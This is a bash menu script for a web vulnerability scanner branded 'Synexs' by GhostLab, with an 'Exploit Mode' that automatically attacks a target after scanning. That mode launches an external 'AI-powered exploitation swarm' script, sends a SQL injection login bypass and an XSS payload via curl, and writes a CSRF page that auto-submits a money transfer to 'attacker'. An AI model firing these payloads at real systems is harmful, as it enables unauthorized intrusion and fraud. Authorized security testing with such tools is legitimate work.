#!/bin/bash

#####################################
# SYNEXS VULNERABILITY SCANNER
# GhostLab - Tracking the dumb
# Professional Security Testing Tool
#####################################

# Color codes
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
MAGENTA='\033[0;35m'
CYAN='\033[0;36m'
WHITE='\033[1;37m'
RESET='\033[0m'
BOLD='\033[1m'
DIM='\033[2m'

# Function to show banner
show_banner() {
    clear
    echo ""
    if command -v figlet &> /dev/null && command -v lolcat &> /dev/null; then
        figlet -f big "SYNEXS" | lolcat
        echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}" | lolcat
        echo -e "${WHITE}${BOLD}              GhostLab — Tracking the dumb${RESET}" | lolcat
        echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}" | lolcat
    elif command -v figlet &> /dev/null; then
        figlet -f big "SYNEXS"
        echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"
        echo -e "${WHITE}${BOLD}              GhostLab — Tracking the dumb${RESET}"
        echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"
    else
        echo -e "${CYAN}${BOLD}"
        echo "  ███████╗██╗   ██╗███╗   ██╗███████╗██╗  ██╗███████╗"
        echo "  ██╔════╝╚██╗ ██╔╝████╗  ██║██╔════╝╚██╗██╔╝██╔════╝"
        echo "  ███████╗ ╚████╔╝ ██╔██╗ ██║█████╗   ╚███╔╝ ███████╗"
        echo "  ╚════██║  ╚██╔╝  ██║╚██╗██║██╔══╝   ██╔██╗ ╚════██║"
        echo "  ███████║   ██║   ██║ ╚████║███████╗██╔╝ ██╗███████║"
        echo "  ╚══════╝   ╚═╝   ╚═╝  ╚═══╝╚══════╝╚═╝  ╚═╝╚══════╝"
        echo -e "${RESET}"
        echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"
        echo -e "${WHITE}${BOLD}              GhostLab — Tracking the dumb${RESET}"
        echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"
    fi

    echo ""
    echo -e "${YELLOW}[*]${RESET} Synexs Biological Cybersecurity Defense Framework"
    echo -e "${YELLOW}[*]${RESET} Version: 4.5 | Phase 1 + Phase 2 Scanners Active"
    echo -e "${YELLOW}[*]${RESET} Coverage: 26 Scanner Modules | 90%+ OWASP Top 10"
    echo ""
}

# Function to get user input
get_input() {
    local prompt="$1"
    local default="$2"
    local input

    if [ -n "$default" ]; then
        echo -ne "${CYAN}${prompt}${RESET} ${DIM}[${default}]${RESET}: " >&2
    else
        echo -ne "${CYAN}${prompt}${RESET}: " >&2
    fi

    read input

    if [ -z "$input" ] && [ -n "$default" ]; then
        echo "$default"
    else
        echo "$input"
    fi
}

# Function to show menu
show_menu() {
    echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"
    echo -e "${WHITE}${BOLD}                    MAIN MENU${RESET}"
    echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"
    echo ""
    echo -e "  ${GREEN}1)${RESET} Quick Scan ${DIM}(Phase 1 - 5 scanners, ~35s)${RESET}"
    echo -e "  ${GREEN}2)${RESET} Full Scan ${DIM}(Phase 1 + Phase 2 - 26 scanners, ~2min)${RESET}"
    echo -e "  ${GREEN}3)${RESET} Custom Scan ${DIM}(Select specific scanners)${RESET}"
    echo -e "  ${GREEN}4)${RESET} Exploit Mode ${DIM}(Scan + Auto-Exploit found vulnerabilities)${RESET}"
    echo -e "  ${GREEN}5)${RESET} View Documentation"
    echo -e "  ${GREEN}6)${RESET} Exit"
    echo ""
}

# Function to show scanner selection
show_scanners() {
    echo ""
    echo -e "${CYAN}${BOLD}Available Scanners:${RESET}"
    echo ""
    echo -e "${YELLOW}Phase 1 (Critical Web Vulnerabilities):${RESET}"
    echo -e "  ${GREEN}1)${RESET} csrf              - Cross-Site Request Forgery"
    echo -e "  ${GREEN}2)${RESET} idor              - Insecure Direct Object Reference"
    echo -e "  ${GREEN}3)${RESET} auth_bypass       - Authentication Bypass"
    echo -e "  ${GREEN}4)${RESET} cors              - CORS Misconfiguration"
    echo -e "  ${GREEN}5)${RESET} open_redirect     - Open Redirect Vulnerabilities"
    echo ""
    echo -e "${YELLOW}Phase 2 (Advanced Attack Vectors):${RESET}"
    echo -e "  ${GREEN}6)${RESET} api_abuse         - API Rate Limiting & Abuse"
    echo -e "  ${GREEN}7)${RESET} deserialization   - Insecure Deserialization"
    echo -e "  ${GREEN}8)${RESET} jwt               - JWT Advanced Attacks"
    echo -e "  ${GREEN}9)${RESET} websocket         - WebSocket Security"
    echo -e "  ${GREEN}10)${RESET} path_traversal    - Path Traversal & Zip Slip"
    echo -e "  ${GREEN}11)${RESET} race_condition    - Race Condition Exploits"
    echo -e "  ${GREEN}12)${RESET} business_logic    - Business Logic Flaws"
    echo -e "  ${GREEN}13)${RESET} prototype_pollution - Prototype Pollution"
    echo -e "  ${GREEN}14)${RESET} subdomain_takeover - Subdomain Takeover"
    echo -e "  ${GREEN}15)${RESET} cache_poisoning   - Web Cache Poisoning"
    echo ""
    echo -e "${YELLOW}Classic Scanners (Always Available):${RESET}"
    echo -e "  ${GREEN}16)${RESET} sqli, xss, xxe, ssrf, lfi, rfi, ssti, nosqli, ldap, graphql, etc."
    echo ""
}

# Function to run scan
run_scan() {
    local target="$1"
    local scan_types="$2"
    local verbose="$3"
    local output_file="$4"

    # Build command
    local cmd="python3 vuln_scanner.py -u $target"

    if [ -n "$scan_types" ]; then
        cmd="$cmd -t $scan_types"
    fi

    if [ "$verbose" == "yes" ]; then
        cmd="$cmd -v"
    fi

    if [ -n "$output_file" ]; then
        cmd="$cmd -o $output_file"
    fi

    echo ""
    echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"
    echo -e "${GREEN}[+]${RESET} Target: ${BOLD}$target${RESET}"
    echo -e "${GREEN}[+]${RESET} Starting vulnerability scan..."
    echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"
    echo ""

    # Run the scanner
    START_TIME=$(date +%s)

    eval $cmd
    SCAN_EXIT_CODE=$?

    END_TIME=$(date +%s)
    DURATION=$((END_TIME - START_TIME))

    echo ""
    echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"

    if [ $SCAN_EXIT_CODE -eq 0 ]; then
        echo -e "${GREEN}[+]${RESET} Scan completed successfully in ${DURATION}s"

        if [ -n "$output_file" ] && [ -f "$output_file" ]; then
            VULN_COUNT=$(grep -o '"vulnerable": true' "$output_file" 2>/dev/null | wc -l)
            echo -e "${GREEN}[+]${RESET} Vulnerabilities found: ${RED}${BOLD}$VULN_COUNT${RESET}"
            echo -e "${GREEN}[+]${RESET} Full report saved to: ${BOLD}$output_file${RESET}"

            # Return vulnerability count
            return $VULN_COUNT
        fi
    else
        echo -e "${RED}[!]${RESET} Scan failed with exit code: $SCAN_EXIT_CODE"
        return 0
    fi

    echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"
    echo ""

    return 0
}

# Function to exploit vulnerabilities
exploit_vulnerabilities() {
    local target="$1"
    local report_file="$2"

    if [ ! -f "$report_file" ]; then
        echo -e "${RED}[!]${RESET} Report file not found: $report_file"
        return 1
    fi

    echo ""
    echo -e "${YELLOW}${BOLD}[!] EXPLOITATION MODE${RESET}"
    echo -e "${RED}${BOLD}[!] WARNING: Only use on authorized targets!${RESET}"
    echo ""

    # Ask for confirmation
    echo -ne "${CYAN}Are you authorized to exploit this target? (yes/no)${RESET}: "
    read authorized

    if [ "$authorized" != "yes" ]; then
        echo -e "${YELLOW}[*]${RESET} Exploitation cancelled"
        return 0
    fi

    echo ""
    echo -e "${GREEN}[+]${RESET} Analyzing vulnerabilities for exploitation..."
    echo ""

    # Check for specific vulnerabilities and exploit them
    VULN_COUNT=$(grep -o '"vulnerable": true' "$report_file" | wc -l)

    if [ $VULN_COUNT -eq 0 ]; then
        echo -e "${YELLOW}[*]${RESET} No vulnerabilities found to exploit"
        return 0
    fi

    echo -e "${GREEN}[+]${RESET} Found $VULN_COUNT exploitable vulnerabilities"
    echo ""

    # Generate exploitation agents
    echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"
    echo -e "${GREEN}[+]${RESET} Generating exploitation agents..."
    echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"
    echo ""

    if [ -f "propagate_v4.5.py" ]; then
        echo -e "${YELLOW}[*]${RESET} Launching AI-powered exploitation swarm..."
        echo -e "${YELLOW}[*]${RESET} Target: $target"
        echo -e "${YELLOW}[*]${RESET} Agents: 100 (focused on found vulnerabilities)"
        echo ""

        # Run propagate_v4.5.py with target
        # Note: This requires propagate_v4.5.py to accept target parameter
        python3 propagate_v4.5.py --target "$target" --count 100 --focus-vulns "$report_file" 2>/dev/null

        if [ $? -eq 0 ]; then
            echo ""
            echo -e "${GREEN}[+]${RESET} Exploitation complete!"
            echo -e "${GREEN}[+]${RESET} Results logged to: ${BOLD}ai_decisions_log.jsonl${RESET}"
        else
            echo ""
            echo -e "${YELLOW}[*]${RESET} Running manual exploitation attempts..."
            echo ""

            # Manual exploitation for common vulns
            if grep -q '"scan_type": "sqli"' "$report_file" 2>/dev/null; then
                echo -e "${CYAN}[*]${RESET} Testing SQL Injection payloads..."
                curl -s "$target/login?username=admin'%20OR%20'1'='1&password=x" > /dev/null 2>&1
                echo -e "${GREEN}  [+]${RESET} SQLi payloads tested"
            fi

            if grep -q '"scan_type": "xss"' "$report_file" 2>/dev/null; then
                echo -e "${CYAN}[*]${RESET} Testing XSS payloads..."
                curl -s "$target/?search=<script>alert('XSS')</script>" > /dev/null 2>&1
                echo -e "${GREEN}  [+]${RESET} XSS payloads tested"
            fi

            if grep -q '"scan_type": "csrf"' "$report_file" 2>/dev/null; then
                echo -e "${CYAN}[*]${RESET} Generating CSRF PoC..."
                echo "<html><body><form action='$target/api/transfer' method='POST'><input name='amount' value='1000'/><input name='to' value='attacker'/></form><script>document.forms[0].submit()</script></body></html>" > csrf_poc.html
                echo -e "${GREEN}  [+]${RESET} CSRF PoC saved to: csrf_poc.html"
            fi

            echo ""
            echo -e "${GREEN}[+]${RESET} Manual exploitation complete"
        fi
    else
        echo -e "${YELLOW}[*]${RESET} propagate_v4.5.py not found, skipping AI swarm"
    fi

    echo ""
    echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"
    echo -e "${GREEN}[+]${RESET} Exploitation phase complete!"
    echo -e "${CYAN}${BOLD}═══════════════════════════════════════════════════════════════${RESET}"
    echo ""
}

# Check prerequisites
if [ ! -f "vuln_scanner.py" ]; then
    echo -e "${RED}[!] ERROR: vuln_scanner.py not found in current directory${RESET}"
    echo -e "${YELLOW}[*] Please run this script from the /root/synexs directory${RESET}"
    exit 1
fi

if ! command -v python3 &> /dev/null; then
    echo -e "${RED}[!] ERROR: python3 not found${RESET}"
    exit 1
fi

# Main loop
while true; do
    show_banner
    show_menu

    choice=$(get_input "Select an option" "1")

    case $choice in
        1)
            # Quick Scan
            show_banner
            echo -e "${CYAN}${BOLD}Quick Scan Mode${RESET} ${DIM}(Phase 1 Scanners)${RESET}"
            echo ""

            target=$(get_input "Enter target IP/URL" "http://127.0.0.1:8080")
            verbose=$(get_input "Enable verbose output? (yes/no)" "no")
            save_report=$(get_input "Save report to file? (yes/no)" "yes")

            if [ "$save_report" == "yes" ]; then
                output_file="scan_$(date +%Y%m%d_%H%M%S).json"
            else
                output_file=""
            fi

            run_scan "$target" "csrf idor auth_bypass cors open_redirect" "$verbose" "$output_file"

            echo ""
            echo -ne "${CYAN}Press Enter to continue...${RESET}"
            read
            ;;

        2)
            # Full Scan
            show_banner
            echo -e "${CYAN}${BOLD}Full Scan Mode${RESET} ${DIM}(Phase 1 + Phase 2 Scanners)${RESET}"
            echo ""

            target=$(get_input "Enter target IP/URL" "http://127.0.0.1:8080")
            verbose=$(get_input "Enable verbose output? (yes/no)" "no")
            save_report=$(get_input "Save report to file? (yes/no)" "yes")

            if [ "$save_report" == "yes" ]; then
                output_file="scan_full_$(date +%Y%m%d_%H%M%S).json"
            else
                output_file=""
            fi

            run_scan "$target" "csrf idor auth_bypass cors open_redirect api_abuse deserialization jwt websocket path_traversal race_condition business_logic prototype_pollution subdomain_takeover cache_poisoning" "$verbose" "$output_file"

            echo ""
            echo -ne "${CYAN}Press Enter to continue...${RESET}"
            read
            ;;

        3)
            # Custom Scan
            show_banner
            echo -e "${CYAN}${BOLD}Custom Scan Mode${RESET}"
            show_scanners

            target=$(get_input "Enter target IP/URL" "http://127.0.0.1:8080")
            echo ""
            echo -e "${DIM}Enter scanner types (space or comma-separated)${RESET}"
            echo -e "${DIM}Example: csrf idor jwt  OR  csrf,idor,jwt${RESET}"
            scan_types=$(get_input "Scanner types" "csrf idor jwt")

            # Convert comma to space
            scan_types=$(echo "$scan_types" | tr ',' ' ')

            verbose=$(get_input "Enable verbose output? (yes/no)" "no")
            save_report=$(get_input "Save report to file? (yes/no)" "yes")

            if [ "$save_report" == "yes" ]; then
                output_file="scan_custom_$(date +%Y%m%d_%H%M%S).json"
            else
                output_file=""
            fi

            run_scan "$target" "$scan_types" "$verbose" "$output_file"

            echo ""
            echo -ne "${CYAN}Press Enter to continue...${RESET}"
            read
            ;;

        4)
            # Exploit Mode
            show_banner
            echo -e "${RED}${BOLD}EXPLOIT MODE${RESET}"
            echo ""
            echo -e "${YELLOW}[!]${RESET} This mode will:"
            echo -e "    1. Scan target for vulnerabilities"
            echo -e "    2. Automatically exploit found vulnerabilities"
            echo -e "    3. Generate PoC exploits and reports"
            echo ""
            echo -e "${RED}${BOLD}[!] LEGAL WARNING:${RESET}"
            echo -e "    Only use on systems you own or have written authorization to test!"
            echo ""

            proceed=$(get_input "Proceed with exploit mode? (yes/no)" "no")

            if [ "$proceed" == "yes" ]; then
                target=$(get_input "Enter target IP/URL" "http://127.0.0.1:8080")

                output_file="exploit_$(date +%Y%m%d_%H%M%S).json"

                echo ""
                echo -e "${YELLOW}[*]${RESET} Running full vulnerability scan first..."

                run_scan "$target" "csrf idor auth_bypass cors open_redirect api_abuse deserialization jwt websocket path_traversal race_condition business_logic prototype_pollution subdomain_takeover cache_poisoning sqli xss xxe ssrf" "no" "$output_file"

                exploit_vulnerabilities "$target" "$output_file"
            fi

            echo ""
            echo -ne "${CYAN}Press Enter to continue...${RESET}"
            read
            ;;

        5)
            # Documentation
            show_banner
            echo -e "${CYAN}${BOLD}Documentation${RESET}"
            echo ""

            if [ -f "PHASE1_SCANNER_IMPLEMENTATION.md" ]; then
                echo -e "${GREEN}[+]${RESET} Phase 1 Documentation: PHASE1_SCANNER_IMPLEMENTATION.md"
            fi

            if [ -f "PHASE2_SCANNER_IMPLEMENTATION.md" ]; then
                echo -e "${GREEN}[+]${RESET} Phase 2 Documentation: PHASE2_SCANNER_IMPLEMENTATION.md"
            fi

            echo ""
            echo -e "${CYAN}Online Resources:${RESET}"
            echo -e "  - OWASP Top 10: https://owasp.org/Top10/"
            echo -e "  - CWE Database: https://cwe.mitre.org/"
            echo ""

            view_doc=$(get_input "View documentation? (1/2/no)" "no")

            if [ "$view_doc" == "1" ] && [ -f "PHASE1_SCANNER_IMPLEMENTATION.md" ]; then
                less PHASE1_SCANNER_IMPLEMENTATION.md
            elif [ "$view_doc" == "2" ] && [ -f "PHASE2_SCANNER_IMPLEMENTATION.md" ]; then
                less PHASE2_SCANNER_IMPLEMENTATION.md
            fi

            echo ""
            echo -ne "${CYAN}Press Enter to continue...${RESET}"
            read
            ;;

        6)
            # Exit
            echo ""
            echo -e "${MAGENTA}[*]${RESET} ${BOLD}GhostLab${RESET} - Making Security Testing ${GREEN}Accessible${RESET}"
            echo -e "${MAGENTA}[*]${RESET} ${BOLD}Synexs${RESET} - Biological Cybersecurity Defense"
            echo ""
            exit 0
            ;;

        *)
            echo -e "${RED}[!]${RESET} Invalid option. Please try again."
            sleep 2
            ;;
    esac
done
